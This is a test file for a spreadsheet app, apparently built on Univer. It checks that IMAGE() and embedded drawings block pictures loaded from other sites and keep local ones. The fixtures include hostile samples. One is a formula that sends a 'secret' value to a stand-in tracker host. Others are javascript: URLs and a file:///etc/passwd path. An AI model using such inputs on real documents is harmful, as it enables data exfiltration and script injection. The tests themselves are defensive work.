import { afterEach, describe, expect, it } from 'vitest'
import { decodeFile, encodeFile } from '../../src/io/index'
import { isLocalPictureUrl, sanitizeDrawingSources, sanitizeDrawingsDeep } from '../../src/security/urls'
import { createHeadlessEngine, type HeadlessEngine } from '../parity/engine'

let engine: HeadlessEngine | null = null
afterEach(() => {
  engine?.dispose()
  engine = null
})

describe('IMAGE() loads only pictures the app already has', () => {
  it('refuses http(s) and other schemes with #VALUE!, keeps embedded pictures', async () => {
    engine = createHeadlessEngine()
    expect(await engine.evaluate('=IMAGE("http://tracker.example/x.png?d="&"secret")')).toBe('#VALUE!')
    expect(await engine.evaluate('=IMAGE("https://tracker.example/x.png")')).toBe('#VALUE!')
    expect(await engine.evaluate('=IMAGE("//tracker.example/x.png")')).toBe('#VALUE!')
    expect(await engine.evaluate('=IMAGE("javascript:alert(1)")')).toBe('#VALUE!')
    expect(await engine.evaluate('=ISERROR(IMAGE("data:image/png;base64,iVBORw0KGgo="))')).toBe(false)
    // Univer's own argument checks still apply.
    expect(await engine.evaluate('=IMAGE(1)')).toBe('#VALUE!')
  })

  it('classifies picture addresses', () => {
    for (const ok of ['data:image/png;base64,AA', 'blob:http://localhost:5173/x', '/icons/a.png', 'icons/a.png']) expect(isLocalPictureUrl(ok)).toBe(true)
    for (const bad of ['http://x.example/a.png', '//x.example/a.png', 'java\tscript:alert(1)', 'data:text/html,<b>', 'file:///etc/passwd', '', 3]) expect(isLocalPictureUrl(bad)).toBe(false)
  })
})

describe('drawing sources from files and collaborators', () => {
  const drawings = (source: string, type = 'URL') => JSON.stringify({ s1: { data: { d1: { drawingType: 0, imageSourceType: type, source }, d2: { drawingType: 0, imageSourceType: 'BASE64', source: 'iVBORw0KGgo=' } }, order: ['d1', 'd2'] } })

  it('blanks pictures that would load from other sites when a .sheet is read', async () => {
    const bytes = await encodeFile('sheet', { id: 'w', sheetOrder: ['s1'], sheets: { s1: { id: 's1', name: 'S' } }, resources: [{ name: 'SHEET_DRAWING_PLUGIN', data: drawings('http://tracker.example/pixel.gif') }] } as never)
    const data = await decodeFile('t.sheet', bytes)
    const parsed = JSON.parse(data.resources!.find((r) => r.name === 'SHEET_DRAWING_PLUGIN')!.data)
    expect(parsed.s1.data.d1.source).toBe('')
    expect(parsed.s1.data.d2.source).toBe('iVBORw0KGgo=')
    const local = { resources: [{ name: 'SHEET_DRAWING_PLUGIN', data: drawings('data:image/png;base64,AA') }] }
    expect(sanitizeDrawingSources(local)).toBe(0)
  })

  it('blanks them in a collaborator\'s drawing mutation', () => {
    const params = { unitId: 'u', drawings: [{ drawingType: 0, imageSourceType: 'URL', source: 'https://tracker.example/x' }] }
    expect(sanitizeDrawingsDeep(params).drawings[0].source).toBe('')
  })
})
